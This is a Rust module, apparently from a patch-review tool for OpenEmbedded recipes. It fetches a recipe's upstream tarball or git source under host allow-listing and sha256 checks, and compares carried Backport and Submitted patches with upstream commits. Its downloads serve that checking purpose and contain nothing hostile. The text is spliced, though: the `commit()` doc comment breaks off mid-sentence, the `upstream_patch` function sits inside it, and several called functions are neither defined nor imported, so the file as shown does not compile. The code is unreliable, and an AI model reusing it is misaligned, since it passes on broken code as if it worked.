//! The upstream source of a recipe, for the check pass's tools
//! (designs/PHASE4.md §7.1).
//!
//! The recipe comes from the patch and is untrusted like the mail: only
//! its first SRC_URI entry is read, with the file name's PV and BPN and
//! OE-Core's mirror variables (`${KERNELORG_MIRROR}`) expanded and nothing
//! else, and only a host the layer or OE-Core's bitbake.conf already
//! fetches from is used. The source is stored as a git tree in the clone, so the tools
//! read it with git and never follow a symlink.

use std::path::Path;
use std::process::Command;

use crate::context::blob;
use crate::finding::{Finding, Severity, Tool};
use crate::git;

const REF: &str = "refs/bodnuti/upstream/";

/// Where a recipe's source comes from.
#[derive(Debug, PartialEq)]
enum Source {
    Tarball { url: String, sha256: String },
    Git { url: String, rev: String },
}

/// The tree of `recipe`'s upstream source, fetched on first use, or why
/// there is none.
pub(crate) fn tree(repo: &Path, commit: &str, recipe: &str) -> Result<String, String> {
    let text = blob(repo, commit, recipe).ok_or("no such recipe")?;
    let (text, mirrored) = mirrors(repo, commit, &text);
    let source = source(recipe, &text)?;
    let (key, host) = match &source {
        Source::Tarball { url, sha256 } => (sha256.clone(), host(url)?),
        Source::Git { url, rev } => (rev.clone(), host(url)?),
    };
    let name = format!("{REF}{key}");
    if let Ok(oid) = git::run(repo, &["rev-parse", "--verify", "-q", &name]) {
        return Ok(oid);
    }
    if !mirrored {
        known_host(repo, commit, host)?;
    }
    let oid = match source {
        Source::Tarball { url, sha256 } => tarball(repo, &url, &sha256)?,
        Source::Git { url, rev } => git_source(repo, &url, &rev)?,
    };
    git::run(repo, &["update-ref", &name, &oid]).map_err(|_| "could not keep the source")?;
    Ok(oid)
}

/// A git source's tree at `rev`: fetched, one commit deep, into a cache
/// repository beside the clone, never into the clone itself (a shallow
/// fetch there made it shallow, and patchtest could not read its trees),
/// then its files stored in the clone as a tree, as a tarball's are.
fn git_source(repo: &Path, url: &str, rev: &str) -> Result<String, String> {
    let common = git::run(
        repo,
        &["rev-parse", "--path-format=absolute", "--git-common-dir"],
    )
    .map_err(|_| "no git dir")?;
    // Not the history cache of `releases`: a shallow fetch here would
    // cut the history it reads.
    let cache = Path::new(common.trim()).join("bodnuti-upstream-src.git");
    if !cache.join("HEAD").is_file() {
        std::fs::create_dir_all(&cache).map_err(|e| e.to_string())?;
        git::run(&cache, &["init", "-q", "--bare"]).map_err(|_| "no cache repository")?;
    }
    let fetch = || {
        git::command(&cache)
            .env("GIT_HTTP_LOW_SPEED_LIMIT", "1000")
            .env("GIT_HTTP_LOW_SPEED_TIME", "60")
            .env("GIT_TERMINAL_PROMPT", "0")
            .args(["fetch", "-q", "--depth", "1", "--no-tags", "--", url, rev])
            .status()
            .is_ok_and(|s| s.success())
    };
    // Another fetch into the same cache at the same time fails this one
    // on its shallow file; once more after it.
    if !fetch() {
        std::thread::sleep(std::time::Duration::from_secs(5));
        if !fetch() {
            return Err("the git fetch failed".into());
        }
    }
    let tmp = tempfile::tempdir().map_err(|_| "no temporary directory")?;
    let dir = tmp.path().join("tree");
    std::fs::create_dir(&dir).map_err(|_| "no directory")?;
    let mut archive = git::command(&cache)
        .args(["archive", "--format=tar", rev])
        .stdout(std::process::Stdio::piped())
        .spawn()
        .map_err(|_| "git archive")?;
    let ok = Command::new("tar")
        .arg("-x")
        .arg("-C")
        .arg(&dir)
        .stdin(archive.stdout.take().ok_or("git archive's output")?)
        .status()
        .is_ok_and(|s| s.success());
    if !archive.wait().is_ok_and(|s| s.success()) || !ok {
        return Err("could not unpack the source".into());
    }
    store_dir(repo, &dir, &tmp.path().join("index"))
}

/// `text` with OE-Core's `${*_MIRROR}` variables replaced by the values its
/// bitbake.conf gives them, from `repo` at `commit` or, for another layer,
/// the OE-Core clone beside it; and whether one was replaced. A mirror's
/// host is one OE-Core fetches from, so it needs no further check.
fn mirrors(repo: &Path, commit: &str, text: &str) -> (String, bool) {
    const CONF: &str = "meta/conf/bitbake.conf";
    if !text.contains("_MIRROR}") {
        return (text.to_string(), false);
    }
    let Some(conf) = blob(repo, commit, CONF)
        .or_else(|| blob(&repo.parent()?.join("openembedded-core"), "HEAD", CONF))
    else {
        return (text.to_string(), false);
    };
    expand_mirrors(text, &conf)
}

/// `text` with each `${*_MIRROR}` bitbake.conf's text `conf` sets to a
/// plain URL replaced, and whether one was.
fn expand_mirrors(text: &str, conf: &str) -> (String, bool) {
    let mut out = String::new();
    let mut rest = text;
    let mut used = false;
    while let Some(start) = rest.find("${") {
        let Some(len) = rest[start..].find('}') else {
            break;
        };
        let name = &rest[start + 2..start + len];
        let url = name
            .ends_with("_MIRROR")
            .then(|| value(conf, name))
            .flatten()
            .filter(|u| u.starts_with("https://") || u.starts_with("http://"))
            .filter(|u| !u.contains(['$', '"', ' ', '\'']));
        out.push_str(&rest[..start]);
        match url {
            Some(url) => {
                out.push_str(url.trim_end_matches('/'));
                used = true;
            }
            None => out.push_str(&rest[start..=start + len]),
        }
        rest = &rest[start + len + 1..];
    }
    out.push_str(rest);
    (out, used)
}

/// The source the first SRC_URI entry of `text` names.
fn source(recipe: &str, text: &str) -> Result<Source, String> {
    let name = recipe
        .rsplit('/')
        .next()
        .and_then(|n| n.strip_suffix(".bb"))
        .ok_or("not a recipe")?;
    let (bpn, pv) = name.rsplit_once('_').ok_or("no version in the file name")?;
    let first = value(text, "SRC_URI")
        .and_then(|v| v.split_whitespace().next().map(str::to_owned))
        .ok_or("no SRC_URI")?;
    let entry = first
        .replace("${BP}", &format!("{bpn}-{pv}"))
        .replace("${BPN}", bpn)
        .replace("${PN}", bpn)
        .replace("${PV}", pv);
    if entry.contains('$') {
        return Err(format!(
            "SRC_URI uses a variable bodnuti does not expand: {entry}"
        ));
    }
    let (url, params) = entry.split_once(';').unwrap_or((&entry, ""));
    let param = |k: &str| {
        params
            .split(';')
            .find_map(|p| p.strip_prefix(k)?.strip_prefix('='))
    };
    if let Some(rest) = url.strip_prefix("git://").or(url.strip_prefix("gitsm://")) {
        let rev = value(text, "SRCREV").ok_or("no SRCREV")?;
        if rev.len() != 40 || !rev.bytes().all(|b| b.is_ascii_hexdigit()) {
            return Err("SRCREV is not a commit id".into());
        }
        let protocol = param("protocol").unwrap_or("git");
        if !matches!(protocol, "https" | "http" | "git") {
            return Err("an unsupported git protocol".into());
        }
        return Ok(Source::Git {
            url: format!("{protocol}://{rest}"),
            rev,
        });
    }
    if !(url.starts_with("https://") || url.starts_with("http://")) {
        return Err("SRC_URI is neither a tarball nor git".into());
    }
    if ![".tar.gz", ".tgz", ".tar.xz", ".tar.bz2", ".tar.zst"]
        .iter()
        .any(|e| url.ends_with(e))
    {
        return Err("SRC_URI is not a tarball".into());
    }
    let sha256 = value(text, "SRC_URI[sha256sum]").ok_or("no sha256sum")?;
    if sha256.len() != 64 || !sha256.bytes().all(|b| b.is_ascii_hexdigit()) {
        return Err("the sha256sum is not a hash".into());
    }
    Ok(Source::Tarball {
        url: url.to_string(),
        sha256: sha256.to_ascii_lowercase(),
    })
}

/// The quoted value of the first plain assignment to `var` (`=`, `?=`,
/// `??=`, `:=`), backslash continuations joined.
fn value(text: &str, var: &str) -> Option<String> {
    let joined = text.replace("\\\n", " ");
    joined.lines().find_map(|line| {
        let rest = line.trim_start().strip_prefix(var)?.trim_start();
        let rest = ["??=", "?=", ":=", "="]
            .iter()
            .find_map(|op| rest.strip_prefix(op))?
            .trim();
        let inner = rest.strip_prefix('"')?;
        Some(inner[..inner.find('"')?].trim().to_string())
    })
}

/// The host of `url`, if it is a name rather than an address.
fn host(url: &str) -> Result<&str, String> {
    let rest = url.split_once("://").ok_or("no scheme")?.1;
    let host = rest.split('/').next().unwrap_or("");
    let ok = host.contains('.')
        && !host.contains(['@', ':', '[', '%'])
        && host
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-')
        && !host.bytes().all(|b| b.is_ascii_digit() || b == b'.');
    if ok {
        Ok(host)
    } else {
        Err("the host is not a plain name".into())
    }
}

/// Whether the layer fetched from `host` before the patch.
fn known_host(repo: &Path, commit: &str, host: &str) -> Result<(), String> {
    let base = format!("{commit}^");
    let pattern = format!("://{host}/");
    let hits = git::run(
        repo,
        &[
            "grep",
            "-l",
            "-F",
            "-e",
            &pattern,
            &base,
            "--",
            "*.bb",
            "*.inc",
            "*.bbclass",
        ],
    )
    .unwrap_or_default();
    if hits.is_empty() {
        Err(format!("the layer fetches nothing from {host}"))
    } else {
        Ok(())
    }
}

/// Fetches, checks and stores a tarball; the tree of its single top
/// directory, or of the whole archive.
// ponytail: no limit on the unpacked size; add one if an archive bomb shows up.
fn tarball(repo: &Path, url: &str, sha256: &str) -> Result<String, String> {
    let tmp = tempfile::tempdir().map_err(|_| "no temporary directory")?;
    let file = tmp.path().join("source");
    let ok = Command::new("curl")
        .args([
            "-fsSL",
            "--proto",
            "=http,https",
            "--proto-redir",
            "=http,https",
            "--max-redirs",
            "5",
            "--max-filesize",
            "209715200",
            "--max-time",
            "300",
            "-o",
        ])
        .arg(&file)
        .arg(url)
        .status()
        .is_ok_and(|s| s.success());
    if !ok {
        return Err("the download failed".into());
    }
    let sum = Command::new("sha256sum")
        .arg(&file)
        .output()
        .map_err(|_| "no sha256sum")?;
    if !String::from_utf8_lossy(&sum.stdout).starts_with(sha256) {
        return Err("the download does not match the recipe's sha256sum".into());
    }
    let dir = tmp.path().join("tree");
    std::fs::create_dir(&dir).map_err(|_| "no directory")?;
    let ok = Command::new("tar")
        .args(["-xf"])
        .arg(&file)
        .arg("-C")
        .arg(&dir)
        .args(["--no-same-owner", "--no-same-permissions"])
        .status()
        .is_ok_and(|s| s.success());
    if !ok {
        return Err("the archive did not unpack".into());
    }
    store_dir(repo, &dir, &tmp.path().join("index"))
}

/// The tree of the files in `dir`, written into `repo`'s objects with a
/// separate index; the single top directory's tree when there is one.
fn store_dir(repo: &Path, dir: &Path, index: &Path) -> Result<String, String> {
    let gitdir = git::run(repo, &["rev-parse", "--absolute-git-dir"]).map_err(|_| "no git dir")?;
    let in_tree = |args: &[&str]| {
        let out = Command::new("git")
            .current_dir(dir)
            .env("GIT_DIR", &gitdir)
            .env("GIT_WORK_TREE", dir)
            .env("GIT_INDEX_FILE", index)
            .args(args)
            .output()
            .ok()
            .filter(|o| o.status.success())?;
        Some(String::from_utf8_lossy(&out.stdout).trim().to_string())
    };
    in_tree(&["add", "-A", "-f", "."]).ok_or("could not store the source")?;
    let tree = in_tree(&["write-tree"]).ok_or("could not store the source")?;
    // An archive of one directory, as most are: that directory.
    let top = git::run(repo, &["ls-tree", &tree]).unwrap_or_default();
    let mut entries = top.lines();
    if let (Some(only), None) = (entries.next(), entries.next())
        && let Some((meta, _)) = only.split_once('\t')
        && let [_, "tree", oid] = meta.split(' ').collect::<Vec<_>>()[..]
    {
        return Ok(oid.to_string());
    }
    Ok(tree)
}

/// The upstream commit a carried patch's `Upstream-Status: Backport
/// [URL]` names, against the patch (designs/PHASE4.md §7): whether the
/// hunks are the same, and the commit's diff when they are not, with the
/// The upstream commit's patch at `raw`, downloaded once and kept in the
/// clone under refs/bodnuti/upstream/.
fn upstream_patch(repo: &Path, raw: &str, hash: &str) -> Result<String, String> {
    let name = format!("{REF}commit-{hash}");
    Ok(match git::run(repo, &["cat-file", "-p", &name]) {
        Ok(text) => text,
        Err(_) => {
            let text = download(raw)?;
            let oid = git::command(repo)
                .args(["hash-object", "-w", "--stdin"])
                .stdin(std::process::Stdio::piped())
                .stdout(std::process::Stdio::piped())
                .spawn()
                .ok()
                .and_then(|mut c| {
                    use std::io::Write;
                    c.stdin.take()?.write_all(text.as_bytes()).ok()?;
                    c.wait_with_output().ok()
                })
                .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
                .ok_or("could not keep the commit")?;
            let _ = git::run(repo, &["update-ref", &name, &oid]);
            text
        }
    })
}

/// trailers upstream has that the carried patch lacks.
pub(crate) fn commit(repo: &Path, commit: &str, patch: &str) -> Result<String, String> {
    let carried = blob(repo, commit, patch).ok_or("no such file")?;
    let (_, url) =
        status_url(&carried, "Backport").ok_or("no Upstream-Status: Backport with a URL")?;
    let (raw, hash) = patch_url(&url)?;
    known_host(repo, commit, host(&raw)?)?;
    let upstream = upstream_patch(repo, &raw, &hash)?;
    let subject = upstream
        .lines()
        .find_map(|l| l.strip_prefix("Subject: "))
        .unwrap_or("?");
    let mut out = format!("Upstream commit {hash}: {subject}\n");
    let missing: Vec<&str> = trailers(&upstream)
        .into_iter()
        .filter(|t| !carried.contains(t))
        .collect();
    out.push_str(&compare(repo, &carried, &upstream, "upstream's"));
    if !missing.is_empty() {
        out.push_str(&format!(
            "\nUpstream's trailers the carried patch lacks:\n{}\n",
            missing.join("\n")
        ));
    }
    // Whether a release has it: a Backport of a commit no release
    // contains is Accepted, not Backport (designs/PHASE4.md §7.4).
    match clone_url(&url)
        .ok_or_else(|| "no clone URL for this host".to_string())
        .and_then(|c| {
            let gitdir = git::run(
                repo,
                &["rev-parse", "--path-format=absolute", "--git-common-dir"],
            )
            .map_err(|_| "no git dir".to_string())?;
            releases(
                &Path::new(gitdir.trim()).join("bodnuti-upstream.git"),
                &c,
                &hash,
            )
        }) {
        Ok(text) => out.push_str(&format!("\n{text}\n")),
        Err(e) => out.push_str(&format!("\nWhich releases contain it is not known: {e}\n")),
    }
    Ok(out)
}

/// The URL to clone for a commit URL: GitHub's and GitLab's repository,
/// cgit's path before /commit. None for gitweb and anything else.
fn clone_url(url: &str) -> Option<String> {
    if let Some((base, _)) = url.split_once("/-/commit/") {
        return Some(format!("{base}.git"));
    }
    if url.contains("://github.com/")
        && let Some((base, _)) = url.split_once("/commit/")
    {
        return Some(format!("{base}.git"));
    }
    for key in ["/commit/?", "/commit?"] {
        if let Some((base, _)) = url.split_once(key) {
            // gcc's and sourceware's cgit serve no git; their clones are
            // under /git/.
            for host in ["https://gcc.gnu.org/cgit/", "https://sourceware.org/cgit/"] {
                if let Some(name) = base.strip_prefix(host) {
                    let root = &host[..host.len() - "cgit/".len()];
                    return Some(format!("{root}git/{}.git", name.trim_end_matches('/')));
                }
            }
            return Some(base.to_string());
        }
    }
    None
}

/// The release tags and branches of `clone` that contain `hash`, fetched
/// as commits only (no trees, no files) into the bare repository `bare`.
fn releases(bare: &Path, clone: &str, hash: &str) -> Result<String, String> {
    if !bare.join("HEAD").is_file() {
        std::fs::create_dir_all(bare).map_err(|e| e.to_string())?;
        git::run(bare, &["init", "-q", "--bare"]).map_err(|_| "no cache repository")?;
    }
    let key: String = clone
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() { c } else { '_' })
        .collect();
    let refs = format!("refs/u/{key}");
    let ok = Command::new("timeout")
        .arg("300")
        .arg("git")
        .arg("-C")
        .arg(bare)
        .env("GIT_HTTP_LOW_SPEED_LIMIT", "1000")
        .env("GIT_HTTP_LOW_SPEED_TIME", "60")
        .env("GIT_TERMINAL_PROMPT", "0")
        .args([
            "fetch",
            "-q",
            "--filter=tree:0",
            "--no-write-fetch-head",
            "--",
            clone,
        ])
        .arg(format!("+refs/tags/*:{refs}/tags/*"))
        .arg(format!("+refs/heads/*:{refs}/heads/*"))
        .status()
        .is_ok_and(|s| s.success());
    if !ok {
        return Err("the history fetch failed".into());
    }
    let full = git::run(
        bare,
        &["rev-parse", "--verify", "-q", &format!("{hash}^{{commit}}")],
    )
    .map_err(|_| "upstream has no such commit".to_string())?;
    let contains = |kind: &str| -> Vec<String> {
        git::run(
            bare,
            &[
                "for-each-ref",
                "--sort=creatordate",
                "--contains",
                full.trim(),
                "--format=%(refname)",
                &format!("{refs}/{kind}/"),
            ],
        )
        .unwrap_or_default()
        .lines()
        .filter_map(|l| {
            l.rsplit_once(&format!("/{kind}/"))
                .map(|(_, n)| n.to_string())
        })
        .collect()
    };
    let tags = contains("tags");
    let heads = contains("heads");
    Ok(if tags.is_empty() {
        // The main branch by name, the rest counted: a mirror may carry
        // dozens of numbered helper branches.
        let main: Vec<&str> = heads
            .iter()
            .map(String::as_str)
            .filter(|h| ["master", "main"].contains(h))
            .collect();
        let shown = if main.is_empty() {
            heads.iter().take(3).map(String::as_str).collect()
        } else {
            main
        };
        let more = heads.len() - shown.len();
        format!(
            "No release tag contains it; the branches that do: {}{}",
            if shown.is_empty() {
                "none".to_string()
            } else {
                shown.join(", ")
            },
            if more > 0 {
                format!(" and {more} more")
            } else {
                String::new()
            }
        )
    } else {
        let more = tags.len().saturating_sub(5);
        format!(
            "First release tags that contain it: {}{}",
            tags.iter().take(5).cloned().collect::<Vec<_>>().join(", "),
            if more > 0 {
                format!(" and {more} more")
            } else {
                String::new()
            }
        )
    })
}

/// Adds, for each carried patch the diff adds or changes, what
/// `commit()` finds upstream, as an "upstream-commit" item.
pub(crate) fn add_commits(ctx: &mut crate::context::PatchContext, repo: &Path) {
    let patches: Vec<String> = ctx
        .diff
        .lines()
        .filter_map(|l| l.strip_prefix("+++ b/"))
        .filter(|p| p.ends_with(".patch") || p.ends_with(".diff"))
        .map(String::from)
        .collect();
    for p in patches {
        match submitted(repo, &ctx.commit, &p) {
            Ok(text) => ctx.add("upstream-submission", &p, &text),
            Err(e) if e.starts_with("no Upstream-Status") => {}
            Err(e) => eprintln!("review: patch {}: submission of {p}: {e}", ctx.index),
        }
        match commit(repo, &ctx.commit, &p) {
            Ok(text) => ctx.add(
                "upstream-commit",
                &p,
                &crate::escalate::cut(&text, crate::context::FILE_CAP),
            ),
            // Most carried patches are no Backport with a URL: not news.
            Err(e) if e.starts_with("no Upstream-Status") => {}
            Err(e) => eprintln!("review: patch {}: upstream commit of {p}: {e}", ctx.index),
        }
    }
}

/// The build diff's text when upstream's build files did not change.
pub(crate) const UNCHANGED: &str = "upstream's build files did not change between the two versions";

/// For a carried patch whose `Upstream-Status: Submitted [URL]` names a
/// GitHub pull request or a GitLab merge request: whether upstream merged
/// it, and as which commit; then the status could be Backport
/// (designs/PHASE4.md §7.5).
pub(crate) fn submitted(repo: &Path, commit: &str, patch: &str) -> Result<String, String> {
    let carried = blob(repo, commit, patch).ok_or("no such file")?;
    let (_, url) =
        status_url(&carried, "Submitted").ok_or("no Upstream-Status: Submitted with a URL")?;
    let api = submission_api(&url).ok_or("not a pull or merge request URL")?;
    known_host(repo, commit, host(&url)?)?;
    let answer = download(&api)?;
    let mut out = merged(&answer).map_or_else(
        || format!("The submission {url} is not merged upstream yet.\n"),
        |sha| format!("The submission {url} was merged upstream as commit {sha}: the status could be Backport with that commit.\n"),
    );
    // The URL may point anywhere: compare its code with the carried hunks.
    match download(&format!("{}.diff", url.trim_end_matches('/'))) {
        Ok(diff) => out.push_str(&compare(repo, &carried, &diff, "the submission's")),
        Err(e) => out.push_str(&format!("The submission's diff is not known: {e}\n")),
    }
    Ok(out)
}

/// The API URL that tells whether a pull or merge request was merged.
fn submission_api(url: &str) -> Option<String> {
    let url = url.trim_end_matches('/');
    let num = |n: &str| {
        n.split(['/', '#', '?'])
            .next()
            .filter(|n| !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()))
            .map(String::from)
    };
    let part = |p: &str| {
        !p.is_empty()
            && p.bytes()
                .all(|b| b.is_ascii_alphanumeric() || b"-_.".contains(&b))
    };
    if let Some(rest) = url.strip_prefix("https://github.com/") {
        let mut it = rest.splitn(4, '/');
        let (o, r, kind, n) = (it.next()?, it.next()?, it.next()?, it.next()?);
        return (kind == "pull" && part(o) && part(r))
            .then(|| num(n).map(|n| format!("https://api.github.com/repos/{o}/{r}/pulls/{n}")))
            .flatten();
    }
    let (base, n) = url.split_once("/-/merge_requests/")?;
    let (scheme_host, project) = base.strip_prefix("https://")?.split_once('/')?;
    project.split('/').all(part).then_some(())?;
    Some(format!(
        "https://{scheme_host}/api/v4/projects/{}/merge_requests/{}",
        project.replace('/', "%2F"),
        num(n)?
    ))
}

/// The merge commit of a GitHub or GitLab answer, if it was merged.
fn merged(json: &str) -> Option<String> {
    let v: serde_json::Value = serde_json::from_str(json).ok()?;
    let done = v["merged"].as_bool() == Some(true) || v["state"].as_str() == Some("merged");
    let sha = v["merge_commit_sha"].as_str().or(v["sha"].as_str())?;
    (done && sha.len() >= 7 && sha.bytes().all(|b| b.is_ascii_hexdigit())).then(|| sha.to_string())
}

/// Files where upstream declares its build options and dependencies.
const BUILD_FILES: [&str; 8] = [
    "meson_options.txt",
    "meson.options",
    "configure.ac",
    "configure.in",
    "CMakeLists.txt",
    "pyproject.toml",
    "setup.py",
    "Cargo.toml",
];

/// For a version upgrade (a recipe renamed to a new version), the diff of
/// upstream's build files between the two versions, as an
/// "upstream-build-diff" item: a new option left on auto-detection, a new
/// dependency the recipe lacks (designs/PHASE4.md §7.3).
pub(crate) fn add_build_diff(ctx: &mut crate::context::PatchContext, repo: &Path) {
    let olds: Vec<String> = ctx
        .items
        .iter()
        .filter(|i| i.kind == "previous-version")
        .map(|i| i.path.clone())
        .collect();
    for (old, new) in upgrades(&ctx.diff, &olds) {
        let before = format!("{}^", ctx.commit);
        let trees = tree(repo, &before, &old).and_then(|o| Ok((o, tree(repo, &ctx.commit, &new)?)));
        match trees {
            Ok((o, n)) => {
                let text = build_diff(repo, &o, &n);
                let text = if text.is_empty() {
                    UNCHANGED.to_string()
                } else {
                    crate::escalate::cut(&text, crate::context::FILE_CAP)
                };
                ctx.add("upstream-build-diff", &new, &text);
            }
            Err(e) => eprintln!(
                "review: patch {}: upstream build diff of {new}: {e}",
                ctx.index
            ),
        }
    }
}

/// Each old recipe paired with the added recipe of the same name in the
/// same directory: `foo_1.0.bb` with `foo_1.1.bb`.
fn upgrades(diff: &str, olds: &[String]) -> Vec<(String, String)> {
    let stem = |p: &str| {
        let (dir, file) = p.rsplit_once('/').unwrap_or(("", p));
        (
            dir.to_string(),
            file.rsplit_once('_').map(|(n, _)| n.to_string()),
        )
    };
    let added: Vec<&str> = diff
        .lines()
        .filter_map(|l| l.strip_prefix("+++ b/"))
        .filter(|p| p.ends_with(".bb"))
        .collect();
    olds.iter()
        .filter_map(|old| {
            let new = added.iter().find(|n| **n != old && stem(n) == stem(old))?;
            Some((old.clone(), new.to_string()))
        })
        .collect()
}

/// The diff of BUILD_FILES between two stored upstream trees.
// ponytail: every directory's build files (x265 keeps CMakeLists.txt in
// source/); a large tree is cut at FILE_CAP by the caller.
fn build_diff(repo: &Path, old: &str, new: &str) -> String {
    let specs: Vec<String> = BUILD_FILES
        .iter()
        .map(|f| format!(":(glob)**/{f}"))
        .collect();
    let mut args = vec!["diff", "--no-color", "--no-ext-diff", old, new, "--"];
    args.extend(specs.iter().map(String::as_str));
    git::run(repo, &args).unwrap_or_default()
}

/// Whether the carried patch's hunks are `other`'s (`whose`, such as
/// "upstream's"): the same patch-id, or else `other`'s diff of the files
/// the carried patch changes and the names of the files it leaves out.
fn compare(repo: &Path, carried: &str, other: &str, whose: &str) -> String {
    if let (Some(a), Some(b)) = (patch_id(repo, carried), patch_id(repo, other))
        && a == b
    {
        return format!("The carried hunks are {whose}: the same patch-id.\n");
    }
    let diff = other.find("diff --git").map_or("", |i| &other[i..]);
    // The diff of the files the carried patch changes; the others by
    // name, so a long change does not crowd out what matters.
    let carried_files: Vec<&str> = carried
        .lines()
        .filter_map(|l| l.strip_prefix("+++ b/"))
        .collect();
    let (mut mine, mut others) = (String::new(), Vec::new());
    for section in diff.split("\ndiff --git ").filter(|s| !s.is_empty()) {
        let section = section.strip_prefix("diff --git ").unwrap_or(section);
        let file = section
            .split_whitespace()
            .nth(1)
            .and_then(|b| b.strip_prefix("b/"))
            .unwrap_or("");
        if carried_files.contains(&file) {
            mine.push_str(&format!("diff --git {section}\n"));
        } else if !file.is_empty() {
            others.push(file);
        }
    }
    let mut out = format!(
        "The carried hunks differ from {whose}. {} diff of the files the carried patch changes:\n{mine}",
        capitalize(whose)
    );
    if !others.is_empty() {
        out.push_str(&format!(
            "{} also changes, and the carried patch does not: {}\n",
            capitalize(whose.trim_end_matches("'s")),
            others.join(", ")
        ));
    }
    out
}

fn capitalize(s: &str) -> String {
    let mut c = s.chars();
    c.next()
        .map_or_else(String::new, |f| f.to_uppercase().chain(c).collect())
}

/// The 1-based line and the URL of a carried patch's
/// `Upstream-Status: <status> [URL]`.
fn status_url(text: &str, status: &str) -> Option<(u32, String)> {
    text.lines().enumerate().find_map(|(n, l)| {
        let rest = l.trim().strip_prefix("Upstream-Status:")?.trim();
        let rest = rest.strip_prefix(status)?;
        let start = rest.find("http")?;
        let url = rest[start..]
            .split([']', ' ', ',', ';'])
            .next()?
            .to_string();
        Some((n as u32 + 1, url))
    })
}

/// The checks that need the network (designs/PHASE4.md §12), on the
/// carried patches the commit `commit` of patch `index` adds or changes:
/// a Backport of a commit no upstream release contains, and a Submitted
/// pull or merge request upstream has merged. A host that does not
/// answer, or a history too large to fetch (gcc), gives no finding and
/// no error: these checks are best effort, logged only.
pub(crate) fn checks(repo: &Path, index: u32, commit: &str) -> Vec<Finding> {
    let mut found = Vec::new();
    let files = git::run(
        repo,
        &[
            "show",
            "--format=",
            "--name-only",
            "--diff-filter=AMR",
            commit,
        ],
    )
    .unwrap_or_default();
    let finding = |check: &str, file: &str, line: u32, message: String| Finding {
        tool: Tool::Bodnuti,
        check: check.into(),
        severity: Severity::Warning,
        patch: Some(index),
        file: Some(file.to_string()),
        line: Some(line),
        message,
    };
    for file in files.lines().filter(|f| f.ends_with(".bb")) {
        if let Some(f) = srcrev_tag(repo, commit, file) {
            found.push(finding("bodnuti.upstream.srcrev-tag", file, f.0, f.1));
        }
    }
    for file in files
        .lines()
        .filter(|f| f.ends_with(".patch") || f.ends_with(".diff"))
    {
        let Some(text) = blob(repo, commit, file) else {
            continue;
        };
        if let Some((line, url)) = status_url(&text, "Backport")
            && let Ok((raw, hash)) = patch_url(&url)
            && host(&raw).and_then(|h| known_host(repo, commit, h)).is_ok()
        {
            match upstream_patch(repo, &raw, &hash) {
                Ok(up) => {
                    let extra = extra_lines(&text, &up);
                    if !extra.is_empty() {
                        // A note, not counted: one merged backport in
                        // seven differs, mostly conflicts resolved on an
                        // older tree; shown so a reviewer sees what code
                        // rides under the upstream link.
                        let mut f = finding(
                            "bodnuti.upstream.backport-differs",
                            file,
                            line,
                            format!(
                                "{} changed line{} not in upstream commit {hash}: {}",
                                extra.len(),
                                if extra.len() == 1 { " is" } else { "s are" },
                                extra
                                    .iter()
                                    .take(3)
                                    .map(|l| format!("`{l}`"))
                                    .collect::<Vec<_>>()
                                    .join(", ")
                            ),
                        );
                        f.severity = Severity::Info;
                        found.push(f);
                    }
                }
                Err(e) => eprintln!("bodnuti: {file}: upstream commit {hash}: {e}"),
            }
        }
        if let Some((line, url)) = status_url(&text, "Submitted")
            && let Some(api) = submission_api(&url)
        {
            if host(&url)
                .and_then(|h| known_host(repo, commit, h))
                .is_err()
            {
                continue;
            }
            match download(&api) {
                Ok(answer) => {
                    if let Some(sha) = merged(&answer) {
                        found.push(finding(
                            "bodnuti.upstream.submission-merged",
                            file,
                            line,
                            format!("upstream merged {url} as commit {sha}: its Upstream-Status is Backport of that commit, not Submitted"),
                        ));
                    }
                }
                Err(e) => eprintln!("bodnuti: {file}: whether {url} was merged: {e}"),
            }
        }
    }
    found
}

/// Whether an upstream check's finding is a note, shown with the style
/// notes and never counted.
pub(crate) fn is_note(check: &str) -> bool {
    matches!(
        check,
        "bodnuti.upstream.backport-differs" | "bodnuti.upstream.srcrev-tag"
    )
}

/// For a recipe whose SRCREV the patch sets, with a release version in
/// its file name and no `tag=` (which BitBake checks itself): the line
/// and a note when upstream has a tag for that version and SRCREV is not
/// its commit. The version claims a release the source is not.
fn srcrev_tag(repo: &Path, commit: &str, recipe: &str) -> Option<(u32, String)> {
    let diff = git::run(repo, &["show", "--format=", commit, "--", recipe]).ok()?;
    if !diff.lines().any(|l| l.starts_with("+SRCREV")) {
        return None;
    }
    let text = blob(repo, commit, recipe)?;
    if text.contains(";tag=") {
        return None;
    }
    let pv = recipe
        .rsplit('/')
        .next()?
        .strip_suffix(".bb")?
        .rsplit_once('_')?
        .1;
    if !pv
        .split('.')
        .all(|p| !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()))
    {
        return None;
    }
    let Ok(Source::Git { url, rev }) = source(recipe, &text) else {
        return None;
    };
    host(&url).and_then(|h| known_host(repo, commit, h)).ok()?;
    let out = Command::new("timeout")
        .args(["60", "git", "ls-remote", "--tags", "--", &url])
        .env("GIT_TERMINAL_PROMPT", "0")
        .output()
        .ok()?;
    let tags = matching_tags(&String::from_utf8_lossy(&out.stdout), pv);
    if tags.is_empty() || tags.iter().any(|(_, sha)| *sha == rev) {
        return None;
    }
    let line = text.lines().position(|l| l.starts_with("SRCREV"))? as u32 + 1;
    Some((
        line,
        format!(
            "SRCREV {} is not the commit of upstream's tag {} ({}): the version names a release the source is not",
            &rev[..12],
            tags[0].0,
            &tags[0].1[..12.min(tags[0].1.len())]
        ),
    ))
}

/// The tags of `git ls-remote --tags` output named for version `pv`
/// (`1.2`, `v1.2`, `foo-1.2`, not `11.2`), each with the commit it
/// points to, annotated tags peeled.
fn matching_tags(ls: &str, pv: &str) -> Vec<(String, String)> {
    let mut tags: Vec<(String, String)> = Vec::new();
    for (sha, name) in ls.lines().filter_map(|l| l.split_once('\t')) {
        let Some(name) = name.strip_prefix("refs/tags/") else {
            continue;
        };
        let (name, peeled) = match name.strip_suffix("^{}") {
            Some(n) => (n, true),
            None => (name, false),
        };
        let Some(head) = name.strip_suffix(pv) else {
            continue;
        };
        if head
            .chars()
            .last()
            .is_some_and(|c| c.is_ascii_alphanumeric())
        {
            continue;
        }
        match tags.iter_mut().find(|(n, _)| n == name) {
            Some(t) if peeled => t.1 = sha.to_string(),
            Some(_) => {}
            None => tags.push((name.to_string(), sha.to_string())),
        }
    }
    tags
}

